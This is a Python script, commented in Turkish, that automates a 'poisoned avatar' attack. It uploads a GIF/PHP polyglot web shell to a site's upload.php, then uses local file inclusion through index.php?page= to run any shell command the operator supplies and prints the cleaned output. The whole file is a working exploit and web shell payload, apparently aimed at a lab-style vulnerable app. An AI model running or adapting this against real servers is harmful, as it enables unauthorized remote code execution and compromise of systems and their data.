#!/usr/bin/env python3
import requests
import re
import argparse

def exploit_lfi_rce(target_base_url: str, command: str, skip_upload: bool = False) -> str:
    target_base_url = target_base_url.rstrip('/')
    
    print(f"[1] Hedef: {target_base_url}")
    print(f"[1] Komut: {command}")
    
    uploaded_filename = "uploads/avatar.gif"
    
    if not skip_upload:
        # --- ADIM 1: Payload Oluşturma ve Yükleme ---
        print("[2] Polyglot payload oluşturulup yükleniyor...")
        payload_content = 'GIF89a<?php system($_GET["cmd"]); ?>'
        
        files = {
            'avatar': ('avatar.gif', payload_content, 'image/gif')
        }
        
        upload_url = f"{target_base_url}/upload.php"
        try:
            r_upload = requests.post(upload_url, files=files, timeout=10)
            if r_upload.status_code == 200:
                print(f"[+] Upload HTTP: {r_upload.status_code}")
                # Yanıtta dosya adını yakala
                match = re.search(r'uploads/([a-zA-Z0-9_\-\.]+\.gif)', r_upload.text)
                if match:
                    uploaded_filename = f"uploads/{match.group(1)}"
                    print(f"[+] Yüklenen Dosya: {uploaded_filename}")
            else:
                print(f"[-] Upload Başarısız: HTTP {r_upload.status_code}")
                return ""
        except requests.exceptions.RequestException as e:
            print(f"[-] Upload Bağlantı Hatası: {e}")
            return ""
    else:
        print("[2] Upload adımı atlandı.")

    # --- ADIM 2: LFI/RCE Tetikleme ---
    print("[3] LFI/RCE tetikleniyor...")
    lfi_url = f"{target_base_url}/index.php"
    params = {
        "page": uploaded_filename,
        "cmd": command
    }
    
    try:
        r_lfi = requests.get(lfi_url, params=params, timeout=15)
        if r_lfi.status_code != 200:
            print(f"[-] LFI Hatası: HTTP {r_lfi.status_code}")
            return ""
        
        print(f"[+] LFI HTTP: {r_lfi.status_code}")
        
        # --- ADIM 3: Çıktı Yakalama ve Temizleme ---
        # 1. <style>, <script> ve <title> bloklarını tamamen sil
        clean_text = re.sub(r'<style[^>]*>.*?</style>', '', r_lfi.text, flags=re.DOTALL)
        clean_text = re.sub(r'<script[^>]*>.*?</script>', '', clean_text, flags=re.DOTALL)
        clean_text = re.sub(r'<title[^>]*>.*?</title>', '', clean_text, flags=re.DOTALL)
        
        # 2. HTML taglarını kaldır
        clean_text = re.sub(r'<[^>]+>', '', clean_text)
        
        # 3. GIF89a prefix'ini temizle
        clean_text = re.sub(r'GIF89a', '', clean_text)
        
        # 4. Form içeriğini filtrele (bilinen string'leri kaldır)
        clean_text = clean_text.replace("Kullanıcı Profil Avatarı Yükle", "")
        clean_text = clean_text.replace("Hesabınız için hareketli bir profil resmi belirleyin. Güvenlik gereği yalnızca .GIF formatı kabul edilmektedir.", "")
        clean_text = clean_text.replace("GIF Yükle", "")
        
        # 5. Boşlukları temizle
        clean_text = re.sub(r'\s+', ' ', clean_text).strip()
        
        # 6. Sonucu döndür
        if clean_text:
            print(f"[+] Komut Çıktısı:\n{'-'*40}\n{clean_text}\n{'-'*40}")
            return clean_text
        else:
            print("[-] Komut çıktısı bulunamadı.")
            print(f"[-] Ham Yanıt (ilk 500 karakter):\n{r_lfi.text[:500]}")
            return ""
            
    except requests.exceptions.RequestException as e:
        print(f"[-] LFI Bağlantı Hatası: {e}")
        return ""

def main():
    parser = argparse.ArgumentParser(description='Zehirli Avatar LFI/RCE Otomasyon Betiği')
    parser.add_argument('--target', required=True, help='Hedef URL')
    parser.add_argument('--cmd', default='whoami', help='Çalıştırılacak shell komutu')
    parser.add_argument('--skip-upload', action='store_true', help='Upload adımını atla (dosya zaten sunucudaysa)')
    args = parser.parse_args()
    
    if not args.target.startswith(('http://', 'https://')):
        args.target = f"http://{args.target}"
        
    print(f"[*] Zehirli Avatar LFI/RCE Otomasyonu Başlatılıyor...")
    print("="*50)
    result = exploit_lfi_rce(args.target, args.cmd, args.skip_upload)
    if result:
        print(f"[*] İşlem Başarılı.")
    else:
        print(f"[*] İşlem Tamamlandı ancak çıktı yakalanamadı.")
    print("="*50)

if __name__ == "__main__":
    main()
